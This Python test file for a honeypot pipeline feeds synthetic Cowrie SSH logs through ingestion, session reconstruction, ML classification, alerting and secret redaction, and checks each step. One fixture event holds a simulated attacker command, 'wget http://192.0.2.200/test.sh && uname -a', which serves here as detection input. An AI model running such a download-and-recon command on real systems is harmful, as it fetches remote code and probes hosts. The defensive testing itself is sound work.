"""End-to-end integration and smoke test for the Intelligent Honeypot System (Step 7).

Exercises:
  - Synthetic Cowrie JSON log ingestion into raw_events.
  - Session reconstruction with lifecycle and feature calculations.
  - ML classification and alert persistence.
  - Verification that repeated monitor passes are completely idempotent (no duplicate events or alerts).
  - Dashboard data queries verification (verifying records and total absence of raw_payload or secrets).
  - Local-only Streamlit smoke test bound strictly to 127.0.0.1 and terminated cleanly.

Guarantees:
  - Uses an isolated tempfile.TemporaryDirectory for all database, log, key, and model paths.
  - Does NOT touch or mutate real configured files in data/ or logs/.
  - No real attacker data, credentials, or execution of payloads.
"""

import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import time
import unittest
import urllib.request

from database import get_connection, init_db
from src.dashboard_data import (
    check_database_status,
    get_alerts,
    get_attacker_summary,
    get_live_events,
    get_overview_metrics,
    get_sessions,
)
from src.ml.classifier import run_training_pipeline
from src.monitor import run_pipeline_pass


class TestEndToEndPipeline(unittest.TestCase):
    """End-to-end integration test verifying complete flow and dashboard query safety."""

    def setUp(self) -> None:
        """Create isolated temporary environment for test files."""
        self.temp_dir = tempfile.TemporaryDirectory()
        self.base_dir = Path(self.temp_dir.name)
        self.db_path = self.base_dir / "e2e_honeypot.db"
        self.log_path = self.base_dir / "e2e_cowrie.json"
        self.model_path = self.base_dir / "e2e_model.joblib"
        self.hmac_key_path = self.base_dir / ".hmac_key"

        # Initialize schema and train synthetic ML model
        init_db(self.db_path)
        run_training_pipeline(n_samples=150, save_path=self.model_path, random_state=42)

    def tearDown(self) -> None:
        """Clean up temporary environment."""
        self.temp_dir.cleanup()

    def test_full_pipeline_pass_and_dashboard_queries(self) -> None:
        """Verify the complete pipeline from raw events to alerts and dashboard read-only queries."""
        # 1. Create synthetic credential-free Cowrie JSON events
        synthetic_events = [
            # Connect event
            {
                "eventid": "cowrie.session.connect",
                "session": "e2e-session-01",
                "src_ip": "192.0.2.45",
                "src_port": 50123,
                "dst_ip": "192.0.2.1",
                "dst_port": 2222,
                "system": "honeypot-sensor-1",
                "protocol": "ssh",
                "timestamp": "2026-11-08T15:00:00.000000Z",
            },
            # Failed login attempt with root probe
            {
                "eventid": "cowrie.login.failed",
                "session": "e2e-session-01",
                "username": "root",
                "password": "synthetic-test-password-abc",
                "timestamp": "2026-11-08T15:00:05.000000Z",
            },
            # Command execution with suspicious tool (wget) and recon (uname)
            {
                "eventid": "cowrie.command.input",
                "session": "e2e-session-01",
                "input": "wget http://192.0.2.200/test.sh && uname -a",
                "timestamp": "2026-11-08T15:00:10.000000Z",
            },
            # File download event
            {
                "eventid": "cowrie.session.file_download",
                "session": "e2e-session-01",
                "url": "http://192.0.2.200/test.sh",
                "outfile": "test.sh",
                "timestamp": "2026-11-08T15:00:12.000000Z",
            },
            # Session closed event with duration
            {
                "eventid": "cowrie.session.closed",
                "session": "e2e-session-01",
                "duration": 20.0,
                "timestamp": "2026-11-08T15:00:20.000000Z",
            },
        ]

        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in synthetic_events:
                f.write(json.dumps(ev) + "\n")

        # 2. Run first monitor pass
        summary_1 = run_pipeline_pass(
            log_path=self.log_path,
            db_path=self.db_path,
            hmac_key_path=self.hmac_key_path,
            model_path=self.model_path,
        )

        self.assertEqual(summary_1["events_processed"], 5)
        self.assertEqual(summary_1["events_inserted"], 5)
        self.assertEqual(summary_1["sessions_reconstructed"], 1)
        self.assertEqual(summary_1["sessions_classified"], 1)
        self.assertGreater(summary_1["alerts_created"], 0)

        # 3. Verify raw_events table in SQLite
        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT COUNT(*) AS cnt FROM raw_events;")
            self.assertEqual(cursor.fetchone()["cnt"], 5)

            # Confirm password was redacted in raw_payload
            cursor.execute("SELECT raw_payload FROM raw_events WHERE event_type = 'cowrie.login.failed';")
            login_payload = cursor.fetchone()["raw_payload"]
            self.assertNotIn("synthetic-test-password-abc", login_payload)
            self.assertIn('"password": "[REDACTED]"', login_payload)

            # 4. Verify reconstructed session
            cursor.execute("SELECT * FROM sessions WHERE session_id = 'e2e-session-01';")
            sess = cursor.fetchone()
            self.assertIsNotNone(sess)
            self.assertEqual(sess["status"], "closed")
            self.assertEqual(sess["source_ip"], "192.0.2.45")
            self.assertAlmostEqual(sess["duration_sec"], 20.0)
            self.assertEqual(sess["login_attempts"], 1)
            self.assertEqual(sess["commands_count"], 1)
            self.assertEqual(sess["downloads_count"], 1)
            self.assertEqual(sess["has_root_attempt"], 1)
            self.assertEqual(sess["has_suspicious_tool"], 1)
            self.assertEqual(sess["has_recon_command"], 1)
            self.assertIsNotNone(sess["predicted_label"])
            self.assertIsNotNone(sess["ml_score"])

            # 5. Verify alerts generated (unauthorized_command and download_attempt)
            cursor.execute("SELECT alert_type, severity FROM alerts WHERE session_id = 'e2e-session-01';")
            alerts = cursor.fetchall()
            alert_types = {a["alert_type"] for a in alerts}
            self.assertIn("unauthorized_command", alert_types)
            self.assertIn("download_attempt", alert_types)
        finally:
            conn.close()

        # 6. Verify idempotency on second pass (no duplicate events or alerts)
        summary_2 = run_pipeline_pass(
            log_path=self.log_path,
            db_path=self.db_path,
            hmac_key_path=self.hmac_key_path,
            model_path=self.model_path,
        )
        self.assertEqual(summary_2["events_inserted"], 0)
        self.assertEqual(summary_2["alerts_created"], 0)

        # 7. Verify dashboard queries return expected records with ZERO leaked secrets or raw payloads
        status_ok, status_msg = check_database_status(self.db_path)
        self.assertTrue(status_ok)

        overview = get_overview_metrics(self.db_path)
        self.assertEqual(overview["total_events"], 5)
        self.assertEqual(overview["total_sessions"], 1)
        self.assertGreater(overview["total_alerts"], 0)

        live_events = get_live_events(db_path=self.db_path)
        self.assertEqual(len(live_events), 5)
        for ev in live_events:
            self.assertNotIn("raw_payload", ev)
            self.assertNotIn("synthetic-test-password-abc", str(ev))
            self.assertNotIn("password", ev)

        sessions_ui = get_sessions(db_path=self.db_path)
        self.assertEqual(len(sessions_ui), 1)
        self.assertEqual(sessions_ui[0]["session_id"], "e2e-session-01")

        attackers_ui = get_attacker_summary(db_path=self.db_path)
        self.assertEqual(len(attackers_ui), 1)
        self.assertEqual(attackers_ui[0]["source_ip"], "192.0.2.45")

        alerts_ui = get_alerts(db_path=self.db_path)
        self.assertGreater(len(alerts_ui), 0)
        for alt in alerts_ui:
            self.assertNotIn("synthetic-test-password-abc", alt["details"])

    def test_cowrie_four_event_lifecycle_regression(self) -> None:
        """Regression test for Cowrie session events (connect, version, kex, closed) sharing uuid.

        Verifies:
          - Cowrie's session-level uuid is NOT treated as an event-level unique ID.
          - All 4 distinct lifecycle events are inserted into raw_events.
          - The reconstructed session is marked 'closed' (not left 'active').
          - Replaying the pass creates 0 duplicate events or sessions.
        """
        cowrie_session_events = [
            {
                "session": "sess-cowrie-reg-1",
                "protocol": "ssh",
                "src_ip": "172.20.0.1",
                "src_port": 53196,
                "eventid": "cowrie.session.connect",
                "sensor": "sensor-alpha",
                "uuid": "747d921a-d674-11f1-8e17-c6f8c89c7558",
                "timestamp": "2026-11-08T12:49:19.839203Z",
                "message": "New connection: 172.20.0.1:53196",
            },
            {
                "session": "sess-cowrie-reg-1",
                "protocol": "ssh",
                "src_ip": "172.20.0.1",
                "src_port": 53196,
                "version": "SSH-2.0-OpenSSH_for_Windows_9.5",
                "eventid": "cowrie.client.version",
                "sensor": "sensor-alpha",
                "uuid": "747d921a-d674-11f1-8e17-c6f8c89c7558",
                "timestamp": "2026-11-08T12:49:19.840777Z",
                "message": "Remote SSH version: SSH-2.0-OpenSSH_for_Windows_9.5",
            },
            {
                "session": "sess-cowrie-reg-1",
                "protocol": "ssh",
                "src_ip": "172.20.0.1",
                "src_port": 53196,
                "hassh": "701158e75b508e76f0410d5d22ef9df0",
                "eventid": "cowrie.client.kex",
                "sensor": "sensor-alpha",
                "uuid": "747d921a-d674-11f1-8e17-c6f8c89c7558",
                "timestamp": "2026-11-08T12:49:19.844440Z",
                "message": "SSH client hassh fingerprint",
            },
            {
                "session": "sess-cowrie-reg-1",
                "protocol": "ssh",
                "src_ip": "172.20.0.1",
                "src_port": 53196,
                "duration_ms": 49,
                "eventid": "cowrie.session.closed",
                "sensor": "sensor-alpha",
                "uuid": "747d921a-d674-11f1-8e17-c6f8c89c7558",
                "timestamp": "2026-11-08T12:49:19.889235Z",
                "message": "Connection lost after 49 milliseconds",
            },
        ]

        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in cowrie_session_events:
                f.write(json.dumps(ev) + "\n")

        # First pass
        summary_1 = run_pipeline_pass(
            log_path=self.log_path,
            db_path=self.db_path,
            hmac_key_path=self.hmac_key_path,
            model_path=self.model_path,
        )

        self.assertEqual(summary_1["events_processed"], 4)
        self.assertEqual(summary_1["events_inserted"], 4)
        self.assertEqual(summary_1["sessions_reconstructed"], 1)

        # Verify all 4 distinct events were inserted
        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT COUNT(*) AS cnt FROM raw_events WHERE session_id = 'sess-cowrie-reg-1';")
            self.assertEqual(cursor.fetchone()["cnt"], 4)

            # Verify session is marked closed
            cursor.execute("SELECT status, duration_sec FROM sessions WHERE session_id = 'sess-cowrie-reg-1';")
            sess = cursor.fetchone()
            self.assertIsNotNone(sess)
            self.assertEqual(sess["status"], "closed")
            self.assertGreaterEqual(sess["duration_sec"], 0.0)
        finally:
            conn.close()

        # Re-run pass should insert 0 duplicates
        summary_2 = run_pipeline_pass(
            log_path=self.log_path,
            db_path=self.db_path,
            hmac_key_path=self.hmac_key_path,
            model_path=self.model_path,
        )
        self.assertEqual(summary_2["events_inserted"], 0)
        self.assertEqual(summary_2["alerts_created"], 0)

    def test_streamlit_local_startup_smoke(self) -> None:
        """Smoke test verifying Streamlit server starts locally on 127.0.0.1 and terminates cleanly."""
        port = 8599
        env = os.environ.copy()
        env["HONEYPOT_DB_PATH"] = str(self.db_path)
        env["HONEYPOT_MODEL_PATH"] = str(self.model_path)
        env["PYTHONUNBUFFERED"] = "1"

        cmd = [
            sys.executable,
            "-m",
            "streamlit",
            "run",
            "app.py",
            f"--server.port={port}",
            "--server.address=127.0.0.1",
            "--server.headless=true",
            "--browser.gatherUsageStats=false",
        ]

        proc = subprocess.Popen(
            cmd,
            env=env,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            cwd=str(Path(__file__).resolve().parent.parent),
        )

        server_responsive = False
        health_url = f"http://127.0.0.1:{port}/_stcore/health"

        try:
            # Poll local health endpoint up to 10 seconds
            for _ in range(20):
                time.sleep(0.5)
                if proc.poll() is not None:
                    # Process died prematurely
                    break
                try:
                    with urllib.request.urlopen(health_url, timeout=1.0) as resp:
                        if resp.status == 200:
                            server_responsive = True
                            break
                except Exception:
                    continue

            self.assertTrue(server_responsive, "Streamlit server did not respond at 127.0.0.1 health endpoint")
        finally:
            # Terminate and clean up cleanly
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                proc.kill()
            if proc.stdout:
                proc.stdout.close()
            if proc.stderr:
                proc.stderr.close()


if __name__ == "__main__":
    unittest.main()
